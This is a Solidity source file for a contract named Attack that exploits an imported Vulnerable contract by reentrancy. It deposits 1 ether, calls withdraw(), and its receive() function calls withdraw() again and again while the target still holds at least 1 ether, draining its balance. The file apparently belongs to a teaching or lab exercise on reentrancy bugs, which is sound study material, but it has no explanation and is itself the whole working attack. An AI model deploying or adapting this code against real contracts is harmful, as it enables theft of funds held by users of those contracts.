// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "./Vulnerable.sol";

contract Attack {

    Vulnerable public vulnerable;

    constructor(address _vulnerable) {
        vulnerable = Vulnerable(_vulnerable);
    }

    receive() external payable {
        if (address(vulnerable).balance >= 1 ether) {
            vulnerable.withdraw();
        }
    }

    function attack() external payable {
        require(msg.value >= 1 ether, "Send ETH");
        vulnerable.deposit{value: 1 ether}();
        vulnerable.withdraw();
    }
}
